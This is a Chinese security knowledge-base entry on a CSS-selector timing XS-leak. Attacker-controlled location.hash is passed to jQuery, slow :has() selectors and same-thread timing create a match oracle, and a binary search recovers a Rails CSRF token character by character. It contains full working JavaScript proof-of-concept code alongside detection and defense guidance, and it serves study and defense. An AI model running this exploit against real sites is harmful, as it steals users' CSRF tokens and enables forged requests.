---
id: web-generic-xs-leaks-css-selector-has-timing-jquery-hash
title: CSS 选择器时序攻击：jQuery $(location.hash) 选择器注入 + :has() 慢选择器右到左短路，同站同线程阻塞计时，逗号并列 + 二分搜索逐字符窃取 iframe 内 CSRF Token
type: scenario
domain: web
path: web/generic/xs-leaks
technique: css-selector-timing-jquery-location-hash-has
tags:
- web
- xs-leaks
- side-channel
- timing-attack
- css-selector
- jquery
- location-hash
- iframe
- same-site
- thread-blocking
- csrf-token
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1420
  verified_at: '2026-12-20T11:27:42+08:00'
  notes: 已对照原文全文核对：jQuery $(location.hash) 注入、:has 短路、同线程阻塞计时、逗号并列二分与回溯代码一致（原文无图片）；未在浏览器实测
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-css-selector-has-timing-jquery-hash/
draft: false
kb_aliases:
- CSS 选择器时序攻击
- CSS selector timing attack
- jQuery selector timing
- location.hash 选择器注入
- :has() 计时 oracle
- jQuery :has 慢选择器
- performance.now 线程阻塞测量
- authenticity_token 时序窃取
---

## 一句话结论

当受害者页面把 `location.hash` 当作 jQuery 选择器执行（如 `$(location.hash)`、`$(document.location.hash)`），攻击者页面就能把任意 CSS 选择器送进 `$()`：用 `:has()` 构造极慢的选择器并拼上 `input[name=authenticity_token][value^='<猜测>']` 前缀条件，浏览器/jQuery（Sizzle）从右到左求值，猜不中时在 `value^=` 处短路立刻返回、猜中则必须继续验证左侧 `:has(...)` 链而耗时极长；由于同站点的攻击者页面与受害者 iframe 跑在同一线程，受害者长时间 JS 会推迟攻击者的 `setTimeout` 回调，用 `performance.now()` 测延迟即可得到「猜中/未中」oracle；再把候选字符用逗号并成选择器列表做二分搜索（配合近似相等判定与回溯纠错）就能逐字符还原 43 字符的 Base64 CSRF Token（如 Rails `authenticity_token`）。

## 原理

- **注入点**：不少站点会写 `$(location.hash)` 或把 hash 直接喂给 jQuery `$()`（如 hashchange 处理函数）。`location.hash` 以 `#` 开头，恰好被当成 CSS/jQuery 选择器求值——攻击者可借 hash 让页面执行任意选择器。
- **选择器短路（从右到左）**：
  - `$("*:has(*:has(*:has(*)) *:has(*:has(*:has(*))) *:has(*:has(*:has(*)))) main[id='site-main']")` 会明显延迟——右端的 `main[id='site-main']` 命中后，还必须检查其左侧 `*:has(...)` 链是否匹配，这部分非常慢；
  - 换成 `main[id='doesntexist']` 立刻返回——右端找不到元素时选择器整体短路，不再求值左侧。
  - 等价于 and/`&&` 的短路语义：耗时只在右端条件成立时才发生。
  - 当时浏览器未实现 `:has()` 伪类，但 jQuery（Sizzle）实现了，故走 jQuery 选择器引擎才有效。
- **把耗时差变成条件 oracle**：
  - 目标选择器 `*:has(*:has(*) *:has(*) *:has(*) *:has(*)) input[name=authenticity_token][value^='x']`：仅当 `authenticity_token` 以 `x` 开头时才会去验证左侧慢 `:has()` 链而耗时；否则快速短路。
  - **计时方式**：受害者站点与攻击者站点在同一线程运行（同站 iframe），受害者页面上长时间运行的 JS 会阻塞攻击者页面的执行。攻击者用 `setTimeout(..., WAIT_TIME)`（如 6ms）后用 `window.performance.now()` 测 Promise 实际解析耗时：若受害者 hashchange 处理（执行选择器）耗时 50ms，回调至少被推迟 50ms。
  - 每次测量前把 iframe 的 `location` 设为 `VICTIM_URL + "#x," + encodeURIComponent(selector) + "," + Math.random()`，末尾随机数保证 `hashchange` 每次触发；前缀 `#x,` 让 hash 成为带逗号的选择器列表形式。
- **二分搜索**：与 SQL 盲注同理，每次查询产出 1 bit。把候选字符集一分为二，用逗号把两半各自拼成「慢选择器 + 属性前缀条件」的选择器列表 `make_selector(prefix, chars)`，分别测量 `t1`、`t2`：命中的一半因为至少一个选择器匹配而走慢路径，耗时长；递归减半直到剩 1 个字符。
- **纠错**：猜错一位会导致后续全部错误；正确与错误查询的时差很大，可用 `approximately_equal(t1,t2)`（`diff <= 0.2*t1 || diff <= 0.2*t2` 视为「未命中」）判断本轮是否无解，`binary_search` 返回 `null`；连续 3 次未命中就回删最后一个字符（backtrack）。
- **目标**：Rails 的 `authenticity_token`（防 CSRF），32 字节 Base64 后 43 字符（忽略末尾 `=`），逐字符搜索字符集 `a-zA-Z0-9+/`。
- **边界（原文 Q&A）**：Chrome 的站点隔离（Site Isolation）可挡——只有同「site」的跨源页面（如 `hack.sheddow.xyz` 与 `labs.sheddow.xyz` 同属 sheddow.xyz）才共享进程/线程，换成 `notsheddow.xyz` 攻击在 Chrome 中失效；`X-Frame-Options` 不能阻止（可用 `window.open` 开新窗口，经 `window.opener` 做同样的攻击）。

## 触发条件

- 受害者页面存在把 `location.hash` 交给 jQuery 选择器执行的代码（`$(location.hash)` 等），并能通过修改 hash 反复触发（如 hashchange 处理器）。
- 攻击者页面与受害者页面同站（同 registrable domain，Chrome 下同一进程/线程）；跨站时被 Site Isolation 隔离（原文实测 `notsheddow.xyz` 无效）。
- 秘密值位于可用 CSS/jQuery 选择器匹配的 DOM 属性中（如 `input[name=authenticity_token][value^='...']`），且页面加载后该元素已在 DOM 中（或在 hashchange 时已存在）。
- 页面使用带 `:has()` 支持的 jQuery/Sizzle 版本（文中当时浏览器原生 :has 尚未实现），且能用一段慢 `:has()` 链拉开毫秒级差距；需要 `async/await` 等较新浏览器。
- 攻击者页面能把受害者页面嵌入 iframe；若被 X-Frame-Options 拦，可改用 `window.open` + `window.opener`。

## 利用步骤

1. 确认目标页存在 `$(location.hash)` 类代码（如 hashchange 处理器里 `$(location.hash).something()`），以及目标 DOM 中有 `input[name=authenticity_token]`。
2. 准备攻击者页面：iframe 嵌入受害者 URL，定义 `get_execution_time(selector)`——记录 `performance.now()`，`setTimeout(6ms)` 后再测一次，把 iframe 的 location 设为 `VICTIM_URL + "#x," + encodeURIComponent(selector) + "," + Math.random()`。
3. 用测试选择器校准：`get_execution_time("p")` 约 10–20ms，`get_execution_time("*:has(*:has(*))")` 约 100ms，确认耗时差可测。
4. 组装 `SLOW_SELECTOR = "*:has(*:has(*) *:has(*) *:has(*) *:has(*))"` 与 `SELECTOR_TEMPLATE = "input[name=authenticity_token][value^='{}']"`。
5. 写 `binary_search(prefix, characters)`：把字符集分半，`make_selector(prefix, half)` 用逗号把每个候选的 `SLOW_SELECTOR + " " + 模板` 拼成选择器列表，分别计时 `t1`、`t2`，耗时长的一半包含正确字符，递归到长度为 1。
6. 写 `bruteforce_token()`：从空前缀开始逐位二分；若 `binary_search` 因两半耗时近似相等返回 `null`，计一次 miss，连续 3 次 miss 就 `token = token.slice(0,-1)` 回溯；否则追加字符并清零 miss，直至到 `TOKEN_LENGTH = 43`。

## PoC

原文给出的核心代码（整理）：

```javascript
const WAIT_TIME = 6;
const VICTIM_URL = "https://labs.sheddow.xyz/fsf.html";

const wait = ms => new Promise(resolve => setTimeout(resolve, ms));

function get_execution_time(selector) {
    var t0 = window.performance.now();
    var p = wait(WAIT_TIME).then(_ => Promise.resolve(measure_time(t0)));
    window.frames[0].location = VICTIM_URL + "#x," + encodeURIComponent(selector) + "," + Math.random();
    return p;
}
function measure_time(t0) { return window.performance.now() - t0; }

const SLOW_SELECTOR = "*:has(*:has(*) *:has(*) *:has(*) *:has(*))";
const SELECTOR_TEMPLATE = "input[name=authenticity_token][value^='{}']";

function make_selector(prefix, characters) {
    return characters.split("").map(c =>
        SLOW_SELECTOR + " " + SELECTOR_TEMPLATE.replace("{}", prefix + c)
    ).join(",");
}

function approximately_equal(t1, t2) {
    var diff = Math.abs(t1 - t2);
    return diff <= 0.2 * t1 || diff <= 0.2 * t2;
}

async function binary_search(prefix, characters) {
    if (characters.length == 1) return characters[0];
    var mid = Math.floor(characters.length / 2);
    var t1 = await get_execution_time(make_selector(prefix, characters.slice(0, mid)));
    var t2 = await get_execution_time(make_selector(prefix, characters.slice(mid)));
    if (approximately_equal(t1, t2)) return null;              // 两半都没命中：本轮作废
    if (t1 < t2) return binary_search(prefix, characters.slice(mid));
    return binary_search(prefix, characters.slice(0, mid));
}

const BASE64_CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/";
const TOKEN_LENGTH = 43;

async function bruteforce_token() {
    var misses = 0, token = "";
    while (token.length < TOKEN_LENGTH) {
        var c = await binary_search(token, BASE64_CHARS);
        if (c === null) { misses++; if (misses == 3) { token = token.slice(0, -1); misses = 0; } }
        else { token += c; misses = 0; }
    }
    return token;
}
```

（原文 demo：`hack.sheddow.xyz/fsf.html` iframe 嵌入受害页 `labs.sheddow.xyz/fsf.html`；`binary_search("", BASE64_CHARS).then(console.log)` 返回首位 `g`。原文正文里的选择器示例中 `input[name=...]` 被排版成了 `inputname=...`，以上按语义修正。）

## 变体与关联

- 变体：目标换成任意可用属性选择器描述的 DOM 值（`input[value^=...]`、`a[href^=...]`、`:contains` 文本等），oracle 结构不变。
- 变体：被 X-Frame-Options 拦时用 `window.open(VICTIM_URL + "#...")` 打开受害者页，攻击者页经 `window.opener` 操作；Chrome 同站判断不变。
- 变体：不局限于 `$(location.hash)`——任何把攻击者可控字符串当选择器求值的代码（`querySelector`、JS 模板选择器）都可能构造类似短路/耗时 oracle。
- 关联：[[web-generic-xs-leaks-css-attribute-selector-exfil]]（CSS 注入属性选择器外带，另一条逐字符窃取 CSRF Token 路线）、[[web-generic-xs-leaks-css-pattern-valid-frame-counting-token]]（:valid 盲注 + 帧计数）、[[web-generic-xs-leaks-css-nonce-substring-parallel-exfil]]、[[web-generic-xs-leaks-timeless-timing-response-order]]（网络层计时侧信道，另一类 timing xs-leak）、[[web-generic-xs-leaks-window-length-frame-counting]]。
- 边界：站点隔离（跨站 iframe 不同进程）时失效；受害者页不在 DOM 中保留秘密值或对 hash 做转义/白名单时失效；测量依赖同线程阻塞，浏览器调度/多核下需多次测量均值。

## 检测与防御

- 检测：页面代码审查搜索 `$(location.hash)`、`$(window.location.hash)`、`querySelector(location.hash)` 等把 hash 当选择器的写法；出站访问中 hash 出现 `:has(`、`[value^=` 等选择器片段；客户端短时间内大量 hashchange 并伴随长时间脚本执行。
- 防御：不要把 `location.hash` 直接交给 `$()`/`querySelector`；如必须，按白名单校验（只允许字母数字 ID）或先用 `CSS.escape`/转义处理；升级到不支持 `:has()` 的查询上下文并不能根治，根本是避免选择器注入；设置 `X-Frame-Options`/`frame-ancestors` 可增加难度（但 window.open 仍可绕）；启用并依赖跨源隔离所需的浏览器行为（站点隔离对同站跨源无效，提示敏感 Token 不宜留在可被前缀匹配的属性中）；敏感 Token 不要放在可从 DOM 属性按前缀判断的位置（如改用不渲染、不可选择器匹配的存储，或一次性 token）。
